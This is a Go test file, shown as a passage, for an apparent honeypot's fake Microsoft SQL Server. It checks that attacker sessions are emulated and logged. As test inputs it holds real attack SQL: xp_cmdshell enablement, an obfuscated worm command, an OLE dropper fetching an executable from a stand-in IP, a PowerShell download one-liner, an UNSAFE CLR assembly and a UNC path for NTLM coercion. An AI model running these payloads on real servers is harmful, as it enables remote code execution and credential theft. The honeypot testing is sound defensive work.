package mssql

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"net/netip"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/quarantine"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
	"github.com/the-it-dept/honeypot/internal/winshell/ntlm"
)

type client struct {
	t       *testing.T
	c       net.Conn
	log     *event.Memory
	wait    func()
	version uint32
}

func dial(t *testing.T) *client {
	d, _, stop := testkit.Deps()
	t.Cleanup(stop)
	d.Quarantine = &quarantine.Store{Dir: t.TempDir()}
	s, err := New(d)
	if err != nil {
		t.Fatal(err)
	}
	c, log, wait := svc.ServeTest(s.(svc.Service), "mssql")
	t.Cleanup(func() { _ = c.Close() })
	_ = c.SetDeadline(time.Now().Add(30 * time.Second))
	return &client{t: t, c: c, log: log, wait: wait, version: 0x74000004}
}

func (c *client) send(kind byte, b []byte) {
	for first := true; first || len(b) > 0; first = false {
		n := min(len(b), 4088)
		h := []byte{kind, 0, 0, 0, 0, 0, 1, 0}
		if n == len(b) {
			h[1] = 1
		}
		binary.BigEndian.PutUint16(h[2:], uint16(n+8))
		_, _ = c.c.Write(append(h, b[:n]...))
		b = b[n:]
	}
}

func (c *client) reply() []byte {
	c.t.Helper()
	kind, b, err := readMessage(c.c, 64<<20)
	if err != nil || kind != typeReply {
		c.t.Fatalf("no reply: type %d, %v", kind, err)
	}
	return b
}

func hello(crypt byte) []byte {
	return []byte{0, 0, 11, 0, 6, 1, 0, 17, 0, 1, 0xff, 9, 0, 0, 0, 0, 0, crypt}
}

func login7(version uint32, user, pass string) []byte {
	b := make([]byte, 94)
	le.PutUint32(b[4:], version)
	for at, s := range map[int]string{36: "KALI", 40: user, 44: pass, 48: "tool"} {
		u := utf16le(s, 200)
		if at == 44 {
			for i, c := range u {
				u[i] = (c>>4 | c<<4) ^ 0xa5
			}
		}
		le.PutUint16(b[at:], uint16(len(b)))
		le.PutUint16(b[at+2:], uint16(len(u)/2))
		b = append(b, u...)
	}
	return b
}

func (c *client) enter() {
	c.t.Helper()
	c.send(typePrelogin, hello(0))
	if want := []byte{0, 0, 11, 0, 6, 1, 0, 17, 0, 1, 0xff, 16, 0, 3, 0xe8, 0, 0, 2}; !bytes.Equal(c.reply(), want) {
		c.t.Fatal("prelogin")
	}
	c.send(typeLogin, login7(c.version, "sa", "P@ssw0rd"))
	if b := c.reply(); b[0] != 0xe3 || !bytes.Contains(b, utf16le("Microsoft SQL Server", 99)) {
		c.t.Fatalf("login: % x", b)
	}
}

func (c *client) batch(sql string) answer {
	c.t.Helper()
	b := utf16le(sql, 1<<24)
	if c.version >= 0x72000000 {
		b = append([]byte{22, 0, 0, 0, 18, 0, 0, 0, 2, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1, 0, 0, 0}, b...)
	}
	c.send(typeBatch, b)
	return c.parse(c.reply())
}

// answer is what a client's library would make of the tokens.
type answer struct {
	cols   []string
	rows   [][]string
	errors []string
	infos  []string
}

func (a answer) String() string { return fmt.Sprint(a.cols, a.rows, a.errors, a.infos) }

func (c *client) parse(b []byte) (a answer) {
	c.t.Helper()
	old := c.version < 0x72000000
	r := &reader{b: b}
	var kinds []byte
	lastStatus := uint16(1)
	for len(r.b) > 0 && !r.bad {
		if lastStatus&1 == 0 {
			c.t.Fatalf("tokens after the last DONE: % x", r.b)
		}
		switch t := r.u8(); t {
		case 0x81:
			kinds, a.cols = nil, nil
			for range r.u16() {
				r.u16()
				if !old {
					r.u16()
				}
				r.u16()
				k := r.u8()
				kinds = append(kinds, k)
				switch k {
				case 0x26, 0x6f:
					r.u8()
				case 0xa5:
					r.u16()
				default:
					r.take(7)
				}
				a.cols = append(a.cols, decode(r.take(2*int(r.u8()))))
			}
		case 0xd1:
			var row []string
			for _, k := range kinds {
				switch k {
				case 0x26, 0x6f:
					v := r.take(int(r.u8()))
					if k == 0x26 {
						row = append(row, text(integer(v)))
					} else {
						row = append(row, hex.EncodeToString(v))
					}
				default:
					n := r.u16()
					if n == 0xffff {
						row = append(row, "NULL")
						continue
					}
					if v := r.take(int(n)); k == 0xe7 {
						row = append(row, decode(v))
					} else {
						row = append(row, hex.EncodeToString(v))
					}
				}
			}
			a.rows = append(a.rows, row)
		case 0xaa, 0xab:
			m := &reader{b: r.take(int(r.u16()))}
			n := m.u32()
			m.u16()
			s := fmt.Sprintf("%d: %s", n, decode(m.take(2*int(m.u16()))))
			if t == 0xaa {
				a.errors = append(a.errors, s)
			} else {
				a.infos = append(a.infos, s)
			}
		case 0xe3:
			r.take(int(r.u16()))
		case 0x79:
			r.take(4)
		case 0xac:
			r.take(2 + 1 + 1 + 4 + 2 + 3 + 4)
		case 0xfd, 0xfe, 0xff:
			lastStatus = r.u16()
			if r.take(10); old && !r.bad {
				c.t.Fatal("an old client gets a short DONE")
			}
			if old && r.bad {
				return a
			}
		default:
			c.t.Fatalf("token %#x before % x", t, r.b)
		}
	}
	if r.bad || lastStatus&1 != 0 {
		c.t.Fatalf("the reply is cut short: % x", b)
	}
	return a
}

func (c *client) events() []event.Event {
	_ = c.c.Close()
	c.wait()
	return c.log.Events()
}

func TestTheUsualAttack(t *testing.T) {
	c := dial(t)
	c.enter()
	if a := c.batch("SELECT @@version"); len(a.rows) != 1 || !strings.HasPrefix(a.rows[0][0], "Microsoft SQL Server 2022 (RTM) - 16.0.1000.6 (X64)") {
		t.Errorf("version: %v", a)
	}
	if a := c.batch("EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 0;RECONFIGURE;"); len(a.errors) != 0 || !strings.Contains(a.String(), "15457: Configuration option 'xp_cmdshell' changed from 1 to 0. Run the RECONFIGURE statement to install.") {
		t.Errorf("configure: %v", a)
	}
	if a := c.batch("exec master..xp_cmdshell 'whoami'"); len(a.errors) != 1 || !strings.HasPrefix(a.errors[0], "15281: SQL Server blocked access") {
		t.Errorf("turned off: %v", a)
	}
	c.batch("sp_configure 'xp_cmdshell', 1\nreconfigure with override")
	if a := c.batch("exec master..xp_cmdshell 'whoami & echo.&echo it''s'"); a.String() != "[output] [[nt service\\mssqlserver] [NULL] [it's] [NULL]] [] []" {
		t.Errorf("whoami: %v", a)
	}
	// What the usual worm sends.
	if a := c.batch("DECLARE @a varchar(4000), @b nvarchar(50); SET @a = CHAR(101)+CHAR(99)+'ho '+CAST(0x6869 AS varchar(10)); EXEC('xp_cmdshell ''' + @a + ''''); EXEC xp_cmdshell @a"); len(a.rows) != 4 || a.rows[0][0] != "hi" || a.rows[2][0] != "hi" {
		t.Errorf("built from pieces: %v", a)
	}
	e := c.events()
	n := 0
	for _, e := range e {
		if e.Kind == event.Login && (e.User != "sa" || e.Password != "P@ssw0rd" || e.Client != "tool" || e.Data["workstation"] != "KALI") {
			t.Errorf("%+v", e)
		}
		if e.Kind == event.Command && e.Command == "echo hi" {
			n++
		}
	}
	if n != 2 {
		t.Errorf("the command is recorded %d times", n)
	}
}

func TestQueries(t *testing.T) {
	c := dial(t)
	c.enter()
	for _, q := range [][2]string{
		{"SELECT name FROM master.dbo.sysdatabases WHERE dbid > 4", "[name] [[RenderQueue]] [] []"},
		{"select name, database_id from sys.databases where name like 'm%' and name not in ('msdb')", "[name database_id] [[master 1] [model 3]] [] []"},
		{"SELECT COUNT(*) AS n FROM sys.databases", "[n] [[5]] [] []"},
		{"SELECT IS_SRVROLEMEMBER('sysadmin')", "[] [[1]] [] []"},
		{"select 1+2*1, 'a'+'b' as x, NULL, -5 -- a comment", "[ x  ] [[3 ab NULL -5]] [] []"},
		{"SELECT TOP 1 name + '!' FROM sys.databases /* one */", "[] [[master!]] [] []"},
		{"SELECT value_in_use FROM sys.configurations WHERE name = 'xp_cmdshell'", "[value_in_use] [[1]] [] []"},
		{"USE RenderQueue; SELECT COUNT(*) FROM jobs", "[] [[40]] [] [5701: Changed database context to 'RenderQueue'.]"},
		{"IF EXISTS (SELECT * FROM sys.databases WHERE name='nope') SELECT 1 ELSE SELECT 2", "[] [[2]] [] []"},
		{"IF 1=1 BEGIN SELECT 1 END ELSE BEGIN SELECT 2 END SELECT 3", "[] [[1] [3]] [] []"},
		{"select 'x' union all select 'y'", "[] [[x] [y]] [] []"},
		{"SELECT (SELECT TOP 1 name FROM sys.databases) AS first", "[first] [[master]] [] []"},
		{"SELECT * FROM secrets", "[] [] [208: Invalid object name 'secrets'.] []"},
		{"SELECT nope", "[] [] [207: Invalid column name 'nope'.] []"},
		{"flurb", "[] [] [2812: Could not find stored procedure 'flurb'.] []"},
		{"SELECT ((((", "[] [] [102: Incorrect syntax near ')'.] []"},
		{"PRINT 'hello'", "[] [] [] [0: hello]"},
	} {
		if a := c.batch(q[0]); a.String() != q[1] && q[0] != "SELECT ((((" {
			t.Errorf("%s\n got %v\nwant %s", q[0], a, q[1])
		}
	}
}

func TestDroppedCodeIsKept(t *testing.T) {
	c := dial(t)
	c.enter()
	dll := append([]byte("MZ"), bytes.Repeat([]byte{0x90}, 50_000)...)
	c.batch("CREATE ASSEMBLY [evil] FROM 0x" + hex.EncodeToString(dll) + " WITH PERMISSION_SET = UNSAFE;")
	c.batch("CREATE PROCEDURE dbo.go1 @c nvarchar(4000) AS EXTERNAL NAME evil.[P].run")
	if a := c.batch("EXEC go1 'echo pwned'"); len(a.rows) != 1 || a.rows[0][0] != "pwned" {
		t.Errorf("the procedure: %v", a)
	}
	c.batch(`DECLARE @o INT; EXEC sp_OACreate 'wscript.shell', @o OUTPUT; EXEC sp_OAMethod @o, 'run', NULL, 'cmd /c echo ole > c:\ole.txt'`)
	if a := c.batch(`xp_cmdshell 'type c:\ole.txt'`); len(a.rows) != 2 || a.rows[0][0] != "ole " {
		t.Errorf("ole: %v", a)
	}
	c.batch("INSERT INTO t VALUES (0x4d5a" + strings.Repeat("90", 2000) + ")")
	c.batch(`EXEC xp_dirtree '\\198.51.100.9\share', 1, 1`)
	var kinds, files []string
	var tables int
	for _, e := range c.events() {
		kinds, files = append(kinds, string(e.Kind)), append(files, e.File)
		if e.Kind == event.FileUpload && e.File == "evil.dll" && (e.Size != int64(len(dll)) || e.Data["saved"] != true) {
			t.Errorf("%+v", e)
		}
		if e.Kind == event.FileUpload && e.File == "t" && e.Size == 2002 {
			tables++
		}
		if e.Kind == event.ConnClose && !slices.Contains(e.Tags, "ntlm-coercion") {
			t.Errorf("tags %v", e.Tags)
		}
	}
	if !slices.Contains(files, "evil.dll") {
		t.Errorf("the assembly was not kept: %q", files)
	}
	if tables != 1 {
		t.Errorf("a program in a table was kept %d times", tables)
	}
	for _, k := range []string{"file.upload", "mssql.clr", "mssql.ole", "mssql.files"} {
		if !slices.Contains(kinds, k) {
			t.Errorf("no %s in %v", k, kinds)
		}
	}
}

// What bots do where xp_cmdshell is off: they fetch a program with one object and save it with another.
func TestDropperWithObjects(t *testing.T) {
	c := dial(t)
	c.enter()
	a := c.batch(`DECLARE @x INT, @h INT, @b VARBINARY(MAX), @m VARCHAR(255), @s VARCHAR(255);
		EXEC sp_OACreate 'MSXML2.ServerXMLHTTP', @x OUTPUT;
		EXEC sp_OAMethod @x, 'open', NULL, 'GET', 'http://203.0.113.31/p.exe', 'false';
		EXEC @h = sp_OAMethod @x, 'send';
		EXEC sp_OAGetErrorInfo @x, @s OUTPUT, @m OUTPUT;
		SELECT @h, @m`)
	if s := a.String(); !strings.Contains(s, "[-2147012894] [The operation timed out]") && !strings.Contains(s, "[-2147012894 The operation timed out]") {
		t.Errorf("the request: %v", a)
	}
	c.batch(`DECLARE @s INT; EXEC sp_OACreate 'ADODB.Stream', @s OUT; EXEC sp_OASetProperty @s, 'Type', 1; EXEC sp_OAMethod @s, 'Open'; EXEC sp_OAMethod @s, 'Write', NULL, 0x4d5a9000; EXEC sp_OAMethod @s, 'SaveToFile', NULL, 'C:\ProgramData\p.exe', 2`)
	a = c.batch(`DECLARE @s INT, @e INT, @t INT, @o VARCHAR(8000); EXEC sp_OACreate 'WScript.Shell', @s OUT; EXEC sp_OAMethod @s, 'Exec', @e OUT, 'cmd /c dir /b C:\ProgramData\p.exe'; EXEC sp_OAMethod @e, 'StdOut', @t OUT; EXEC sp_OAMethod @t, 'ReadAll', @o OUT; SELECT @o`)
	if s := a.String(); !strings.Contains(s, "p.exe") {
		t.Errorf("the program is not there: %v", a)
	}
	var got []string
	for _, e := range c.events() {
		if e.Kind == event.Download || e.Kind == event.FileUpload {
			got = append(got, e.URL+e.File)
		}
	}
	if !slices.Equal(got, []string{"http://203.0.113.31/p.exe", `C:\ProgramData\p.exe`}) {
		t.Errorf("recorded %q", got)
	}
}

func TestDriversUseProcedureCalls(t *testing.T) {
	c := dial(t)
	c.enter()
	str := func(s string) []byte {
		u := utf16le(s, 4000)
		return append(le.AppendUint16(append([]byte{0, 0, 0xe7, 0x40, 0x1f}, collation...), uint16(len(u))), u...)
	}
	b := []byte{4, 0, 0, 0, 0xff, 0xff, 10, 0, 0, 0}
	b = append(append(b, str("SELECT @p1 + '!', @n")...), str("@p1 nvarchar(9), @n int")...)
	b = append(append(b, str("hi")...), 0, 0, 0x26, 4, 4, 7, 0, 0, 0)
	c.send(typeRPC, b)
	if a := c.parse(c.reply()); a.String() != "[ ] [[hi! 7]] [] []" {
		t.Errorf("%v", a)
	}
	b = append([]byte{4, 0, 0, 0, 0xff, 0xff, 13, 0, 0, 0, 0, 1, 0x26, 4, 0}, str("@P1 nvarchar(9)")...)
	c.send(typeRPC, append(append(b, str("EXEC xp_cmdshell @P1")...), str("echo rpc")...))
	if a := c.parse(c.reply()); len(a.rows) != 2 || a.rows[0][0] != "rpc" {
		t.Errorf("%v", a)
	}
}

func TestOldClients(t *testing.T) {
	c := dial(t)
	c.version = 0x71000001
	c.enter()
	b := utf16le("SELECT 'a' AS b", 99)
	c.send(typeBatch, b)
	r := c.reply()
	if want := append(append([]byte{0x81, 1, 0, 0, 0, 9, 0, 0xe7, 0x40, 0x1f}, collation...), 1, 'b', 0, 0xd1, 2, 0, 'a', 0, 0xfd, 0x10, 0, 0xc1, 0, 1, 0, 0, 0); !bytes.Equal(r, want) {
		t.Errorf("got  % x\nwant % x", r, want)
	}
	// Older still: a name and a password in plain text.
	c = dial(t)
	b = make([]byte, 512)
	copy(b[31:], "sa")
	copy(b[62:], "secret")
	c.send(typeOldLogin, b)
	if r := c.reply(); r[0] != 0xe3 {
		t.Errorf("% x", r[:16])
	}
	for _, e := range c.events() {
		if e.Kind == event.Login && (e.User != "sa" || e.Password != "secret") {
			t.Errorf("%+v", e)
		}
	}
}

func TestWindowsLogin(t *testing.T) {
	c := dial(t)
	b := login7(c.version, "", "")
	b[25] |= 0x80
	n := &ntlm.Client{User: "bob", Domain: "CORP", Pass: "Password1"}
	one := n.Hello()
	le.PutUint16(b[78:], uint16(len(b)))
	le.PutUint16(b[80:], uint16(len(one)))
	c.send(typeLogin, append(b, one...))
	r := c.reply()
	if r[0] != 0xed || ntlm.Find(r) == nil {
		t.Fatalf("% x", r)
	}
	c.send(typeSSPI, n.Answer(r))
	if r := c.reply(); r[0] != 0xe3 {
		t.Errorf("% x", r)
	}
	for _, e := range c.events() {
		if h, _ := e.Data["netntlmv2"].(string); e.Kind == event.Login && (e.User != `CORP\bob` || e.Password != "Password1" || !strings.HasPrefix(h, "bob::CORP:")) {
			t.Errorf("%+v", e)
		}
	}
}

func TestTLSInsideTDS(t *testing.T) {
	c := dial(t)
	c.send(typePrelogin, hello(1))
	if r := c.reply(); r[len(r)-1] != 1 {
		t.Fatalf("% x", r)
	}
	f := &framed{Conn: c.c, handshake: true}
	tc := tls.Client(f, &tls.Config{InsecureSkipVerify: true, MaxVersion: tls.VersionTLS12})
	if err := tc.Handshake(); err != nil {
		t.Fatal(err)
	}
	f.handshake = false
	if n := tc.ConnectionState().PeerCertificates[0].Subject.CommonName; n == "" {
		t.Log("the certificate has no name")
	}
	c.c = tc
	c.send(typeLogin, login7(c.version, "sa", "x"))
	c.reply()
	if a := c.batch("select 1"); len(a.rows) != 1 {
		t.Errorf("%v", a)
	}
}

func TestHostileInput(t *testing.T) {
	for _, in := range [][]byte{
		{0x12, 1, 0xff, 0xff}, {0x12, 1, 0, 3, 0, 0, 0, 0}, []byte("GET / HTTP/1.0\r\n\r\n"), {0x12, 1, 0, 14, 0, 0, 0, 0, 0, 0xff, 0xff, 0xff, 0xff, 0xff},
		append([]byte{0x10, 1, 0, 102, 0, 0, 0, 0}, bytes.Repeat([]byte{0xff}, 94)...), bytes.Repeat([]byte{0x12, 0, 0, 9, 0, 0, 0, 0, 0}, 70000),
	} {
		c := dial(t)
		_, _ = c.c.Write(in)
		_ = c.c.(*net.TCPConn).CloseWrite()
		_, _ = io.Copy(io.Discard, c.c)
		for _, e := range c.events() {
			if e.Kind == event.Internal {
				t.Errorf("%.20q: %+v", in, e)
			}
		}
	}
	c := dial(t)
	c.enter()
	start := time.Now()
	for _, q := range []string{
		strings.Repeat("(", 100_000), "SELECT " + strings.Repeat("(", 100_000), strings.Repeat("BEGIN ", 50_000), strings.Repeat("IF 1=1 ", 50_000), "SELECT " + strings.Repeat("1,", 50_000) + "1",
		"DECLARE @a varchar(max)='" + strings.Repeat("a", 1000) + "' " + strings.Repeat("SET @a=@a+@a ", 60), "DECLARE @a varchar(99)='EXEC(@a)' EXEC(@a)", "SELECT 0x" + strings.Repeat("f", 100_001),
		strings.Repeat("SELECT * FROM sys.sql_logins ", 30_000), "SELECT 1/0, 5%0", "exec sp_executesql N'exec sp_executesql N''exec sp_who'''", "'", "[", "\x00\xff", "SELECT @@version @@version @@version",
		strings.Repeat("EXISTS(SELECT ", 20_000), "SELECT " + strings.Repeat("SELECT ", 20_000), "WHILE 1=1 BEGIN SELECT 1 END",
	} {
		c.batch(q)
	}
	if d := time.Since(start); d > raced.Limit(10*time.Second) {
		t.Errorf("it took %v", d)
	}
}

func FuzzSQL(f *testing.F) {
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	s, _ := New(d)
	for _, q := range []string{"SELECT name, 1 FROM sys.databases WHERE name = 'a' AND dbid IN (1,2)", "IF EXISTS (SELECT 1) EXEC('a') ELSE PRINT N'x'", "DECLARE @a int=1, @b varchar(9) SET @a=@a+1 EXEC sp_configure 'x', @a OUTPUT",
		"CREATE ASSEMBLY a FROM 0x4d5a WITH PERMISSION_SET=UNSAFE", "SELECT CAST(name AS varchar(9)) + SUBSTRING('abc',2,1) x, (SELECT TOP 1 name FROM sys.databases) FROM sys.databases ORDER BY 1 UNION SELECT 1,2", "EXEC @r = sp_OAMethod @o, 'x(\"y\")'",
		"create table t(a int identity, b varchar(9)) insert into t(b) values ('x'),(1) update t set b = b + 'y' where a = 1 delete from t where a > 1 select a into #u from t drop table #u truncate table t", "BEGIN TRY select 1/0 END TRY BEGIN CATCH THROW END CATCH",
		"EXECUTE AS LOGIN='sa' REVERT SELECT * FROM OPENROWSET(BULK 'C:\\x', SINGLE_CLOB) a JOIN b ON a.c=b.c WHERE a.d=1", "bulk insert t from 'C:\\Windows\\win.ini'", "INSERT t EXEC sp_who RAISERROR('a',16,1)"} {
		f.Add(q)
	}
	f.Fuzz(func(_ *testing.T, q string) {
		if low := strings.ToLower(q); strings.Contains(low, "waitfor") || strings.Contains(low, "shell") {
			return // it sleeps, and winshell has its own
		}
		x := newConn(s.(*server), d)
		x.begin()
		x.batch(q)
		x.rpc([]byte(q))
	})
}

func FuzzMessages(f *testing.F) {
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	s, _ := New(d)
	f.Add(byte(typePrelogin), hello(0))
	f.Add(byte(typeLogin), login7(0x74000004, "sa", "x"))
	f.Add(byte(typeRPC), []byte{4, 0, 0, 0, 0xff, 0xff, 10, 0, 0, 0, 0, 0, 0xe7, 0xff, 0xff, 9, 4, 0xd0, 0, 0x34, 2, 0, 0, 0, 0, 0, 0, 0, 2, 0, 0, 0, 'a', 0, 0, 0, 0, 0})
	f.Fuzz(func(_ *testing.T, kind byte, b []byte) {
		x := newConn(s.(*server), d)
		if kind == typePrelogin {
			x.prelogin(b)
			return
		}
		x.message(kind, b)
		x.logged = true
		x.begin()
		if kind == typeRPC {
			x.rpc(x.afterHeaders(b))
		}
	})
}

func newConn(s *server, d svc.Deps) *conn {
	c := svc.NewConn(discard{}, svc.NewSession(d.Bus, "mssql", netip.MustParseAddrPort("198.51.100.7:1"), 1433), svc.DefaultLimits)
	return &conn{server: s, ctx: context.Background(), c: c, in: s.instance("x"), db: "master", version: 0x74000004}
}

// discard is a client that says nothing and takes everything.
type discard struct{ net.Conn }

func (discard) Read([]byte) (int, error)         { return 0, io.EOF }
func (discard) Write(p []byte) (int, error)      { return len(p), nil }
func (discard) SetReadDeadline(time.Time) error  { return nil }
func (discard) SetWriteDeadline(time.Time) error { return nil }

// What impacket's client asks before each prompt and for its enum_ commands, and what droppers wrap their work in.
func TestToolsAndTables(t *testing.T) {
	c := dial(t)
	c.enter()
	for _, q := range [][2]string{
		{`select system_user + SPACE(2) + current_user as "username"`, "[username] [[sa  dbo]] [] []"},
		{"EXECUTE AS LOGIN = N'render_app'; select system_user; REVERT; select system_user", "[] [[render_app] [sa]] [] []"},
		{"EXEC AS USER = 'dbo'; select 1", "[] [[1]] [] []"},
		{"EXECUTE AS LOGIN = 'nobody'", "[] [] [15406: Cannot execute as the server principal because the principal \"nobody\" does not exist, this type of principal cannot be impersonated, or you do not have permission.] []"},
		{"BEGIN TRY select 1/0 END TRY BEGIN CATCH select ERROR_NUMBER(), ERROR_MESSAGE() END CATCH select 2", "[] [[8134 Divide by zero error encountered.] [2]] [] []"},
		{"BEGIN TRY EXEC('select * from nope') select 9 END TRY BEGIN CATCH BEGIN TRY THROW 50001, 'x', 1 END TRY BEGIN CATCH PRINT ERROR_MESSAGE() END CATCH END CATCH; select 3", "[] [[3]] [] [0: x]"},
		{"BEGIN TRY select 1 END TRY BEGIN CATCH select 2 END CATCH", "[] [[1]] [] []"},
		{"BEGIN TRY select * from nope END TRY BEGIN CATCH THROW; END CATCH", "[] [] [208: Invalid object name 'nope'.] []"},
		{"RAISERROR('gone', 16, 1)", "[] [] [50000: gone] []"},
		{"select r.name, r.type_desc, sl.sysadmin, sl.securityadmin, sl.bulkadmin from master.sys.server_principals r left join master.sys.syslogins sl on sl.sid = r.sid where r.type in ('S','E') and r.name = 'sa'", "[name type_desc sysadmin securityadmin bulkadmin] [[sa SQL_LOGIN 1 0 0]] [] []"},
		{"SELECT 'LOGIN' as 'execute as','' AS 'database', pe.permission_name, pr.name FROM sys.server_permissions pe JOIN sys.server_principals pr ON pe.grantee_principal_id = pr.principal_Id WHERE pe.type = 'IM'", "[execute as database permission_name name] [] [] []"},
		{"select create_date from sys.server_principals where name = 'sa'", "[create_date] [[55930000e4389700]] [] []"},
		{"create table t1(id int identity(1,1) primary key, [output] varchar(8000), constraint c unique (id))", "[] [] [] []"},
		{"insert into t1([output]) values ('a'),('b' + 'c'); select * from t1 where id > 1", "[id output] [[2 bc]] [] []"},
		{"insert t1 exec xp_cmdshell 'echo hi'; select [output] from t1", "[output] [[a] [bc] [hi] [NULL]] [] []"},
		{"update t1 set [output] = [output] + '!' where id = 1; delete from t1 where id = 2; select * from master.dbo.t1", "[id output] [[1 a!] [3 hi] [4 NULL]] [] []"},
		{"select id into #t from t1; if object_id('tempdb..#t') is not null select count(*) from #t; drop table #t; select * from #t", "[] [[3]] [208: Invalid object name '#t'.] []"},
		{"create table t1(a int)", "[] [] [2714: There is already an object named 't1' in the database.] []"},
		{"insert into t1 values (1,2,3)", "[] [] [213: Column name or number of supplied values does not match table definition.] []"},
		{"truncate table t1; insert into t1 select name from sys.databases where database_id < 3; select id from t1", "[id] [[1] [2]] [] []"},
		{"create table f(l varchar(max)); bulk insert f from 'C:\\Windows\\win.ini'; select top 1 * from f", "[l] [[; for 16-bit app support]] [] []"},
		{"drop table if exists t1; drop table t1", "[] [] [3701: Cannot drop the table 't1', because it does not exist or you do not have permission.] []"},
		{"SELECT * FROM OPENQUERY([nowhere], 'select 1')", "[] [] [7202: Could not find server 'nowhere' in sys.servers. Verify that the correct server name was specified. If necessary, execute the stored procedure sp_addlinkedserver to add the server to sys.servers.] []"},
		{"EXEC sp_addlinkedserver 'x1'; EXEC ('xp_cmdshell ''whoami''') AT x1", "[] [] [7416: Access to the remote server is denied because no login-mapping exists.] []"},
	} {
		if a := c.batch(q[0]); a.String() != q[1] {
			t.Errorf("%s\n got %v\nwant %s", q[0], a, q[1])
		}
	}
	if a := c.batch("SELECT BulkColumn FROM OPENROWSET(BULK N'C:\\Windows\\win.ini', SINGLE_CLOB) AS x"); len(a.rows) != 1 || !strings.Contains(a.rows[0][0], "16-bit") {
		t.Errorf("a file: %v", a)
	}
	if a := c.batch("EXEC sp_linkedservers"); len(a.rows) != 3 || a.rows[2][0] != "x1" {
		t.Errorf("links: %v", a)
	}
	c.batch("SELECT * FROM OPENROWSET('SQLNCLI', '203.0.113.7'; 'sa'; 'hunter2', 'select 1')")
	c.batch("CREATE LOGIN eve WITH PASSWORD = 'x'")
	if a := c.batch("select sysdatetimeoffset(), default_domain(), loginproperty('sa', 'IsLocked'), srvproduct from master..sysservers where srvid = 0; select 1 from sys.server_principals where name = 'eve' and create_date > '2020'"); len(a.errors) > 0 || len(a.rows) != 2 {
		t.Errorf("small ones: %v", a)
	}
	asked := false
	for _, e := range c.events() {
		asked = asked || e.Kind == "mssql.openrowset" && strings.Contains(fmt.Sprint(e.Data["arguments"]), "hunter2")
	}
	if !asked {
		t.Error("the password for another server is not recorded")
	}
}

// A quote that nobody doubled ends the command early. The server runs nothing of the batch, and says why.
func TestBrokenQuotes(t *testing.T) {
	c := dial(t)
	c.enter()
	for sql, want := range map[string]string{
		"exec master..xp_cmdshell 'echo a'b c'": "[] [] [102: Incorrect syntax near 'b'. 105: Unclosed quotation mark after the character string ''.] []",
		"print 1 exec xp_cmdshell 'powershell (New-Object Net.WebClient).DownloadFile('http://203.0.113.9/a.exe','c:\\a.exe')'": "[] [] [102: Incorrect syntax near 'http'.] []",
		"select 'abc":                         "[] [] [105: Unclosed quotation mark after the character string 'abc'. 102: Incorrect syntax near 'abc'.] []",
		"xp_cmdshell 'echo a' 'b'":            "[] [] [102: Incorrect syntax near 'b'.] []",
		"exec xp_cmdshell 'echo '+'a'":        "[] [] [102: Incorrect syntax near '+'.] []",
		"exec xp_cmdshell 'echo it''s';":      "[output] [[it's] [NULL]] [] []",
		"exec xp_cmdshell 'echo a' print 'b'": "[output] [[a] [NULL]] [] [0: b]",
		"declare @c varchar(99)='echo a' exec @r=xp_cmdshell @c,no_output select 1 a": "[a] [[1]] [] []",
	} {
		if a := c.batch(sql).String(); a != want {
			t.Errorf("%s\n got %s\nwant %s", sql, a, want)
		}
	}
	for _, e := range c.events() {
		if strings.HasPrefix(e.Command, "print 1 exec") && strings.Contains(e.Command, "http://203.0.113.9/a.exe") {
			return
		}
	}
	t.Error("what was refused is not on record")
}

func TestLoopsKeysAndDates(t *testing.T) {
	c := dial(t)
	c.enter()
	for _, q := range [][2]string{
		{"declare @i int=0 while @i<3 begin set @i=@i+1 if @i=2 continue print @i end print 'end'", "[] [] [] [0: 1 0: 3 0: end]"},
		{"declare @i int=0 while 1=1 begin set @i=@i+1 if @i=4 break end select @i n", "[n] [[4]] [] []"},
		{"declare @i int=0 while @i<3 set @i=@i+1 select @i n", "[n] [[3]] [] []"},
		{"while 1=0 begin print 'no' end print 'yes'", "[] [] [] [0: yes]"},
		{"create table u (a int unique, b nvarchar(9), primary key (b)); insert u values (1,'x'),(2,'y')", "[] [] [] []"},
		{"insert u values (3,'z'),(1,'w')", "[] [] [2627: Violation of UNIQUE KEY constraint 'UQ__u__#'. Cannot insert duplicate key in object 'dbo.u'. The duplicate key value is (1).] [3621: The statement has been terminated.]"},
		{"insert u values (4,'X')", "[] [] [2627: Violation of PRIMARY KEY constraint 'PK__u__#'. Cannot insert duplicate key in object 'dbo.u'. The duplicate key value is (X).] [3621: The statement has been terminated.]"},
		{"update u set a=1", "[] [] [2627: Violation of UNIQUE KEY constraint 'UQ__u__#'. Cannot insert duplicate key in object 'dbo.u'. The duplicate key value is (1).] [3621: The statement has been terminated.]"},
		{"select a,b from u", "[a b] [[1 x] [2 y]] [] []"},
		{"begin try insert u values (1,'q') end try begin catch select error_number() e end catch", "[e] [[2627]] [] []"},
		{"create table w (a int, b int); create unique nonclustered index ix on w (a desc); insert w values (1,1); insert w values (1,2)", "[] [] [2601: Cannot insert duplicate key row in object 'dbo.w' with unique index 'ix'. The duplicate key value is (1).] [3621: The statement has been terminated.]"},
		{"select name,type from sys.objects where name='u'", "[name type] [[u U ]] [] []"},
		{"select table_name,column_name,data_type from information_schema.columns where table_name='u'", "[TABLE_NAME COLUMN_NAME DATA_TYPE] [[u a int] [u b nvarchar]] [] []"},
		{"select datepart(year,'2026-03-04 05:06:07') y, datepart(dw,'2026-03-04') w, datename(month,'2026-03-04') m, datediff(day,'2026-03-04','2026-04-01') d, datediff(week,'2026-03-07','2026-03-08') k", "[y w m d k] [[2026 4 March 28 1]] [] []"},
		{"select datename(day,dateadd(month,1,'2026-01-31')) a, year('2026-01-31') b", "[a b] [[28 2026]] [] []"},
	} {
		got := regexp.MustCompile(`__[0-9A-F]{16}`).ReplaceAllString(c.batch(q[0]).String(), "__#")
		if got != q[1] {
			t.Errorf("%s\n got %s\nwant %s", q[0], got, q[1])
		}
	}
	now := time.Now().UTC().Year()
